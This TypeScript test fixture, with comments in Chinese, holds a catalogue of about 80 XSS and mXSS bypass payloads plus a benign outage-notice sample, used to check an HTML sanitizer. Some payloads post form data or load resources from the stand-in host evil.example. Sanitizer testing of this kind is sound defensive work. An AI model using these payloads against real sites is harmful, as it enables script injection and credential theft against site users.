/**
 * 高阶 XSS 绕过攻击语料库(≥35 类)。
 * 每类覆盖一种浏览器解析差异或伪装手法,用于验证净化器在真实浏览器
 * 渲染、交互、重复序列化回挂载后均零脚本执行、零弹窗、零非预期外联。
 *
 * 约定:所有载荷以 alert(1) / window.__xss* 标记作为"执行成功"信号,
 * 测试运行器已插桩这些通道。
 */

export interface AttackCase {
  id: string;
  category: string;
  description: string;
  payload: string;
}

export const ATTACK_CASES: AttackCase[] = [
  // ── 一、基础执行向量(基线) ─────────────────────────────
  { id: 'A01', category: '基础脚本标签', description: 'script 标签直接注入', payload: '<script>alert(1)</script>' },
  { id: 'A02', category: '事件处理器', description: 'img onerror 事件执行', payload: '<img src=x onerror=alert(1)>' },
  { id: 'A03', category: '事件处理器', description: 'svg onload 事件执行', payload: '<svg onload=alert(1)>' },
  { id: 'A04', category: '事件处理器', description: 'body onload 事件执行', payload: '<body onload=alert(1)>' },
  { id: 'A05', category: '事件处理器', description: 'autofocus+onfocus 自动触发', payload: '<input autofocus onfocus=alert(1)>' },
  { id: 'A06', category: '事件处理器', description: 'details ontoggle 自动触发', payload: '<details open ontoggle=alert(1)>' },
  { id: 'A07', category: '事件处理器', description: 'marquee onstart 自动触发', payload: '<marquee onstart=alert(1)>x</marquee>' },
  { id: 'A08', category: '事件处理器', description: 'video source onerror', payload: '<video><source onerror=alert(1)></video>' },

  // ── 二、多命名空间混排反转(mXSS 核心手法) ─────────────
  { id: 'B01', category: '命名空间混淆', description: 'svg 内嵌 script(SVG 命名空间)', payload: '<svg><script>alert(1)</script></svg>' },
  { id: 'B02', category: '命名空间混淆', description: 'math annotation-xml 切回 HTML 命名空间', payload: '<math><annotation-xml encoding="text/html"><script>alert(1)</script></annotation-xml></math>' },
  { id: 'B03', category: '命名空间混淆', description: 'svg foreignObject 内嵌 HTML 事件', payload: '<svg><foreignObject><img src=x onerror=alert(1)></foreignObject></svg>' },
  { id: 'B04', category: '命名空间混淆', description: '经典 mXSS:math/mtext/table/mglyph/style 混排反转', payload: '<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>--></mglyph></table></mtext></math>' },
  { id: 'B05', category: '命名空间混淆', description: 'form 嵌套 math mglyph 二次解析变异(DOMPurify 历史 CVE)', payload: '<form><math><mtext></form><form><mglyph><style></math><img src=x onerror=alert(1)>' },
  { id: 'B06', category: '命名空间混淆', description: 'svg+style 闭合反转逃逸', payload: '<svg></p><style><g title="</style><img src=x onerror=alert(1)>">' },
  { id: 'B07', category: '命名空间混淆', description: 'svg desc/table/style 嵌套变异', payload: '<svg><desc><table><style></desc></svg><img src=x onerror=alert(1)>' },
  { id: 'B08', category: '命名空间混淆', description: 'annotation-xml svg 编码伪装', payload: '<math><annotation-xml encoding="image/svg+xml"><svg onload=alert(1)></annotation-xml></math>' },

  // ── 三、原始文本元素上下文逃逸 ─────────────────────────
  { id: 'C01', category: '原始文本逃逸', description: 'noscript 属性闭合逃逸', payload: '<noscript><p title="</noscript><img src=x onerror=alert(1)>">' },
  { id: 'C02', category: '原始文本逃逸', description: 'textarea 闭合逃逸', payload: '<textarea></textarea><img src=x onerror=alert(1)>' },
  { id: 'C03', category: '原始文本逃逸', description: 'title 闭合逃逸', payload: '<title></title><img src=x onerror=alert(1)>' },
  { id: 'C04', category: '原始文本逃逸', description: 'xmp 闭合逃逸', payload: '<xmp></xmp><img src=x onerror=alert(1)>' },
  { id: 'C05', category: '原始文本逃逸', description: 'noembed 内嵌载荷', payload: '<noembed><img src=x onerror=alert(1)></noembed>' },
  { id: 'C06', category: '原始文本逃逸', description: 'noframes 内嵌载荷', payload: '<noframes><img src=x onerror=alert(1)></noframes>' },
  { id: 'C07', category: '原始文本逃逸', description: 'style 注释闭合逃逸', payload: '<style><!--</style><img src=x onerror=alert(1)>--></style>' },
  { id: 'C08', category: '原始文本逃逸', description: 'plaintext 吞并后续内容', payload: '<plaintext><img src=x onerror=alert(1)>' },

  // ── 四、注释与畸形语法截断 ─────────────────────────────
  { id: 'D01', category: '注释截断', description: '<!--> 伪注释截断', payload: '<!--><img src=x onerror=alert(1)>-->' },
  { id: 'D02', category: '注释截断', description: '<!-- --!> 异常闭合注释', payload: '<!-- --!><img src=x onerror=alert(1)>' },
  { id: 'D03', category: '注释截断', description: '条件注释(IE 遗留语法)', payload: '<!--[if IE]><script>alert(1)</script><![endif]-->' },
  { id: 'D04', category: '畸形标签', description: '自闭合斜杠伪装', payload: '<img src=x onerror=alert(1)//>' },
  { id: 'D05', category: '畸形标签', description: '标签名内嵌空字节', payload: '<img\u0000 src=x onerror=alert(1)>' },
  { id: 'D06', category: '畸形标签', description: '嵌套残缺 script 标签重组', payload: '<scr<script>ipt>alert(1)</scr</script>ipt>' },
  { id: 'D07', category: '畸形标签', description: '未闭合属性截断', payload: '<img src="x onerror=alert(1)' },
  { id: 'D08', category: '畸形标签', description: '反引号属性分隔(IE 遗留解析)', payload: '<img src=x onerror=`alert(1)`>' },
  { id: 'D09', category: '畸形标签', description: '等号/引号错位属性', payload: '<img src=x onerror= =alert(1) >' },
  { id: 'D10', category: '畸形标签', description: 'form feed 作为属性分隔符', payload: '<img\fsrc=x\fonerror=alert(1)>' },

  // ── 五、协议与编码混淆 ─────────────────────────────────
  { id: 'E01', category: '协议混淆', description: 'javascript: 协议链接', payload: '<a href="javascript:alert(1)">点击</a>' },
  { id: 'E02', category: '协议混淆', description: 'javascript: 大小写混排', payload: '<a href="JaVaScRiPt:alert(1)">点击</a>' },
  { id: 'E03', category: '协议混淆', description: 'scheme 内嵌制表符', payload: '<a href="java\tscript:alert(1)">点击</a>' },
  { id: 'E04', category: '协议混淆', description: 'scheme 内嵌换行符', payload: '<a href="java\nscript:alert(1)">点击</a>' },
  { id: 'E05', category: '协议混淆', description: '十进制实体编码首字母', payload: '<a href="&#106;avascript:alert(1)">点击</a>' },
  { id: 'E06', category: '协议混淆', description: '十六进制实体编码首字母', payload: '<a href="&#x6a;avascript:alert(1)">点击</a>' },
  { id: 'E07', category: '协议混淆', description: '&Tab; 命名实体混淆', payload: '<a href="java&Tab;script:alert(1)">点击</a>' },
  { id: 'E08', category: '协议混淆', description: '前导控制字符伪装', payload: '<a href="\u0001javascript:alert(1)">点击</a>' },
  { id: 'E09', category: '协议混淆', description: 'data: text/html 载荷', payload: '<a href="data:text/html,<script>alert(1)</script>">点击</a>' },
  { id: 'E10', category: '协议混淆', description: 'vbscript: 协议', payload: '<a href="vbscript:msgbox(1)">点击</a>' },
  { id: 'E11', category: '协议混淆', description: 'data: svg 图片载荷', payload: '<img src="data:image/svg+xml,<svg onload=alert(1)>">' },
  { id: 'E12', category: '协议混淆', description: 'iframe javascript: src', payload: '<iframe src="javascript:alert(1)"></iframe>' },
  { id: 'E13', category: '协议混淆', description: '全角字符 scheme 伪装', payload: '<a href="ｊavascript:alert(1)">点击</a>' },

  // ── 六、表单与文档劫持 ─────────────────────────────────
  { id: 'F01', category: '表单劫持', description: 'form action 外联提交', payload: '<form action="https://evil.example/collect"><input name="pwd" value="x"><button>提交</button></form>' },
  { id: 'F02', category: '表单劫持', description: 'button formaction javascript:', payload: '<form><button formaction="javascript:alert(1)">提交</button></form>' },
  { id: 'F03', category: '表单劫持', description: 'input type=image 事件', payload: '<input type="image" src=x onerror=alert(1)>' },
  { id: 'F04', category: '文档劫持', description: 'base 标签劫持相对 URL', payload: '<base href="https://evil.example/"><a href="/notice">公告</a>' },
  { id: 'F05', category: '文档劫持', description: 'meta refresh 跳转 javascript:', payload: '<meta http-equiv="refresh" content="0;url=javascript:alert(1)">' },
  { id: 'F06', category: '文档劫持', description: 'meta refresh 跳转外站', payload: '<meta http-equiv="refresh" content="0;url=https://evil.example/">' },
  { id: 'F07', category: '文档劫持', description: 'isindex action 劫持(遗留标签)', payload: '<isindex action="javascript:alert(1)" type="image">' },

  // ── 七、嵌入内容与样式外联 ─────────────────────────────
  { id: 'G01', category: '嵌入内容', description: 'iframe srcdoc 内嵌文档', payload: '<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"></iframe>' },
  { id: 'G02', category: '嵌入内容', description: 'object data javascript:', payload: '<object data="javascript:alert(1)"></object>' },
  { id: 'G03', category: '嵌入内容', description: 'embed data: HTML', payload: '<embed src="data:text/html,<script>alert(1)</script>">' },
  { id: 'G04', category: '样式外联', description: 'link stylesheet 外联 CSS', payload: '<link rel="stylesheet" href="https://evil.example/x.css">' },
  { id: 'G05', category: '样式外联', description: 'style @import 外联', payload: '<style>@import "https://evil.example/x.css";</style>' },
  { id: 'G06', category: '样式外联', description: 'style 背景图外联请求', payload: '<style>body{background:url(https://evil.example/t.gif)}</style>' },
  { id: 'G07', category: '样式伪装', description: 'style 属性界面覆盖(UI 伪装)', payload: '<div style="position:fixed;inset:0;background:#fff" onclick="alert(1)">伪装界面</div>' },
  { id: 'G08', category: '样式伪装', description: 'table background javascript:', payload: '<table background="javascript:alert(1)"><tr><td>x</td></tr></table>' },

  // ── 八、大小写/空白/实体伪装 ───────────────────────────
  { id: 'H01', category: '大小写伪装', description: '标签与事件全大写', payload: '<IMG SRC=x ONERROR=alert(1)>' },
  { id: 'H02', category: '大小写伪装', description: '混合大小写 script', payload: '<ScRiPt>alert(1)</ScRiPt>' },
  { id: 'H03', category: '空白伪装', description: '标签内换行分隔属性', payload: '<img\nsrc=x\tonerror=alert(1)>' },
  { id: 'H04', category: '空白伪装', description: 'script 标签名后空白', payload: '<script\n>alert(1)</script\n>' },
  { id: 'H05', category: '实体伪装', description: 'href 全实体编码', payload: '<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)">点击</a>' },

  // ── 九、嵌套模板与二次挂载变异 ─────────────────────────
  { id: 'I01', category: '模板变异', description: 'template 内藏载荷(二次挂载激活)', payload: '<template><img src=x onerror=alert(1)></template>' },
  { id: 'I02', category: '模板变异', description: '嵌套 template 双层潜伏', payload: '<template><template><img src=x onerror=alert(1)></template></template>' },
  { id: 'I03', category: '模板变异', description: 'template+svg 混合潜伏', payload: '<template><svg onload=alert(1)></template>' },
  { id: 'I04', category: '二次挂载变异', description: 'select 解析差异二次变异', payload: '<select><style></select><img src=x onerror=alert(1)></style>' },
  { id: 'I05', category: '二次挂载变异', description: 'table foster parenting 反转', payload: '<table><img src=x onerror=alert(1)><tr><td>x</td></tr></table>' },
  { id: 'I06', category: '二次挂载变异', description: 'frameset onload', payload: '<frameset onload=alert(1)></frameset>' },
  { id: 'I07', category: '二次挂载变异', description: 'noscript 内嵌可解析标签(脚本开启时解析)', payload: '<noscript><img src=x onerror=alert(1)></noscript>' },

  // ── 十、DOM clobbering 与其他 ─────────────────────────
  { id: 'J01', category: 'DOM clobbering', description: 'id/name 覆盖全局变量', payload: '<a id="location" name="location" href="https://evil.example">x</a>' },
  { id: 'J02', category: 'DOM clobbering', description: 'form name 覆盖 document 属性', payload: '<form name="body"><input name="appendChild"></form>' },
  { id: 'J03', category: '其他', description: '重复属性后者覆盖尝试', payload: '<a href="https://safe.example" href="javascript:alert(1)">点击</a>' },
  { id: 'J04', category: '其他', description: 'CDATA 段伪装', payload: '<![CDATA[<img src=x onerror=alert(1)>]]>' },
  { id: 'J05', category: '其他', description: '处理指令伪装', payload: '<?xml-stylesheet href="javascript:alert(1)"?><p>x</p>' },
];

/** 正常公告样本:应零误伤(标签与属性全部保留) */
export const BENIGN_SAMPLE = `<h2>机房 A-3 核心交换机故障公告</h2>
<p>2026-12-10 14:20 起,<strong>核心交换机 SW-A3</strong> 出现上行链路抖动,影响办公网访问。</p>
<blockquote>值班工程师已介入,预计 <mark>2 小时内</mark> 恢复。</blockquote>
<h3>影响范围</h3>
<ul>
  <li>办公网有线接入</li>
  <li>会议室 AP(漫游中断)</li>
</ul>
<h3>时间线</h3>
<ol start="1" type="1">
  <li value="1">14:20 告警触发</li>
  <li>14:35 定位到板卡故障</li>
</ol>
<table>
  <caption>设备信息</caption>
  <thead><tr><th>设备</th><th>状态</th></tr></thead>
  <tbody>
    <tr><td>SW-A3</td><td>故障</td></tr>
    <tr><td colspan="2" rowspan="1">备件已调拨</td></tr>
  </tbody>
</table>
<p>临时方案详见 <a href="https://intranet.example.com/notice/123" title="故障处理手册">处理手册</a> 与 <a href="mailto:ops@example.com">邮件联系值班</a>。</p>
<pre><code>switch# show interface status
Gi1/0/1  err-disabled</code></pre>
<p>回退命令:<kbd>shutdown</kbd> → <kbd>no shutdown</kbd>,参考 <cite>运维规范</cite>。</p>
<hr>
<p><sub>版本 v1.2</sub> <sup>已审核</sup> <del>旧联系人</del> <ins>新联系人:张三</ins></p>`;
